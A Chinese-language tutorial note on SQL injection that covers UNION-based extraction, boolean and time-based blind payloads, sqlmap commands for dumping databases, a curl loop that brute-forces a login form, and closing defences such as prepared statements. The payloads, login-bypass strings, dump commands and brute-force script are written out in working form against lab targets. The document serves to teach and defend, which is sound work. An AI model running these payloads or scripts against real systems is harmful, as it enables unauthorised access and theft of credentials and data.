---
title: "SQL 注入：从手工注入到 sqlmap"
description: "联合查询、布尔盲注、时间盲注的判断与利用，以及 sqlmap 的 GET / POST 两种跑法"
author: 薛易灿
date: 2026-03-20
tags: [sqli, sqlmap, mysql, web]
category: Web
type: note
draft: false
difficulty: hard
featured: true
status: published
---

## 原理：拼接

SQL 注入的成因只有一句话：**用户输入被当成 SQL 语句的一部分执行**。

```php
$sql = "SELECT * FROM users WHERE id = " . $_GET['id'];
```

传入 `1 UNION SELECT ...` 时，数据库看到的是两条查询合并后的结果，而不是一个数字。

MySQL 5.0 之后自带 `information_schema` 库，里面记录了所有库名、表名、列名。它本来是为了兼容 SQL 标准，但也让注入的门槛降到了「会写 SELECT」：

| 表 | 关键字段 | 用途 |
|----|----------|------|
| `information_schema.schemata` | `schema_name` | 所有数据库名 |
| `information_schema.tables` | `table_schema`、`table_name` | 库对应的表 |
| `information_schema.columns` | `table_name`、`column_name` | 表对应的列 |

## 一、有回显：联合查询

前提是页面会把查询结果打印出来。步骤固定：

```sql
-- ① 判断注入点
id=1'

-- ② 判断列数（直到不报错）
id=1 ORDER BY 3

-- ③ 找回显位
id=-1 UNION SELECT 1,2,3

-- ④ 当前库
id=-1 UNION SELECT 1,2,database()

-- ⑤ 表名
id=-1 UNION SELECT 1,2,group_concat(table_name)
     FROM information_schema.tables
     WHERE table_schema='sqli_one'

-- ⑥ 列名
id=-1 UNION SELECT 1,2,group_concat(column_name)
     FROM information_schema.columns
     WHERE table_name='staff_users'

-- ⑦ 取数据
id=-1 UNION SELECT 1,2,group_concat(username,':',password SEPARATOR '<br>')
     FROM staff_users
```

几个细节：

- 第 ③ 步用 `-1` 是为了让原查询查不到数据，页面只显示联合查询的结果
- `group_concat()` 把多行合并成一行，默认逗号分隔；`SEPARATOR '<br>'` 换成换行，方便阅读
- 列数不对会直接报错，所以 ② 是必须的

## 二、无回显：盲注

页面不显示查询结果，只显示「登录成功 / 失败」时，就只能一次问一个布尔问题。

```sql
-- 原查询
SELECT * FROM users WHERE username='%username%' AND password='%password%' LIMIT 1;

-- 恒真，直接绕过登录
SELECT * FROM users WHERE username='' AND password='' OR 1=1;-- 
```

### 布尔盲注

思路是把「猜字符」变成「判断题」，用 `LIKE` 的通配符逐位逼近：

```sql
-- 判断库名首字母是不是 s
' UNION SELECT 1,2,3 WHERE database() LIKE 's%';--

-- 判断表名首字母
' UNION SELECT 1,2,3 FROM information_schema.tables
  WHERE table_schema='sqli_three' AND table_name LIKE 'a%';--

-- 判断列名（找到一个后要排除，避免重复命中）
' UNION SELECT 1,2,3 FROM information_schema.columns
  WHERE table_schema='sqli_three' AND table_name='users'
  AND column_name LIKE 'a%' AND column_name != 'id';--

-- 判断用户名 / 密码
' UNION SELECT 1,2,3 FROM users WHERE username LIKE 'admin%';--
' UNION SELECT 1,2,3 FROM users WHERE username='admin' AND password LIKE 'a%';--
```

字母表 26 个 + 数字，逐位枚举的请求量是可控的；实际写脚本时用二分法（`ASCII(SUBSTR(...)) > mid`）能把每位的请求数从 26 次降到 7 次左右。

### 时间盲注

页面连「成功/失败」都不区分时，用响应时间当信号：

```sql
' UNION SELECT SLEEP(5),2;--
```

返回慢了 5 秒，说明语句被执行了。把 `SLEEP(5)` 换成 `IF(条件, SLEEP(5), 0)`，就得到一个可以逐位提问的布尔通道。

时间盲注慢，但适用面最广——只要注入点存在，几乎一定能打通。

## 三、sqlmap

手工注入用来理解原理，实际项目里用工具跑。

### GET 型

```bash
sqlmap -u "http://target/search?cat=1" --dbs
sqlmap -u "http://target/search?cat=1" -D ai --tables
sqlmap -u "http://target/search?cat=1" -D ai -T users --dump
```

三个参数对应三件事：`--dbs` 列库，`-D ... --tables` 列表，`-D ... -T ... --dump` 导数据。

### POST 型

先把请求包保存成文件（Burp 里右键 Copy to file）：

```http
POST /blood/nl-search.php HTTP/1.1
Host: 10.10.17.116
Content-Type: application/x-www-form-urlencoded
Content-Length: 16

blood_group=B%2B
```

然后用 `-r` 读取，用 `-p` 指定参数：

```bash
sqlmap -r req.txt -p blood_group --dbs
sqlmap -r req.txt -p blood_group -D blood --tables
sqlmap -r req.txt -p blood_group -D blood -T users --columns
```

`-r` 的好处是 Cookie、Referer、Content-Type 全部原样带上，不用一个个手写。

### 什么时候不该用 sqlmap

- 目标有 WAF 且会封 IP 时，跑之前先确认测试范围
- 生产库上 `--dump` 可能拖垮数据库，先跟甲方确认
- 有明确参数时手注更快，工具的前期探测反而慢

## 四、手写脚本：理解工具在做什么

弱口令登录框用 curl 循环就能跑，原理和 Hydra、Burp Intruder 完全一样：

```bash
for pass in $(cat passwords.txt); do
  echo "Trying: $pass"
  response=$(curl -s -X POST \
    -d "username=admin&password=$pass" \
    http://10.48.137.208/bruteforce.php)
  if echo "$response" | grep -q "Welcome"; then
    echo "[+] Password found: $pass"
    break
  fi
done
```

- `$(cat passwords.txt)` 逐行读字典
- `curl -s` 静默模式，去掉进度条
- `grep -q` 只判断是否命中，不打印

自己写一遍的意义在于：知道工具的「成功判定」是怎么来的，遇到自定义返回格式时才知道怎么改。

## 五、防御

1. **预编译**：`PDO` 或 `mysqli` 的 `prepare`，参数永远不拼进 SQL
2. **最小权限**：Web 账号只给业务库的增删改查，不给 `FILE`、不给跨库
3. **错误不回显**：把 `mysqli_error` 的输出写日志，不要返回前端
4. **关掉堆叠查询**：`mysqli_query` 不支持多语句，能挡掉一部分写文件的路子
5. **WAF 只当补丁**：关键字过滤能被注释、大小写、编码绕过，不能替代预编译

注入的本质是「数据和代码没分开」。预编译之所以有效，是因为它从机制上把这两者分开了，而不是靠过滤几个关键字。
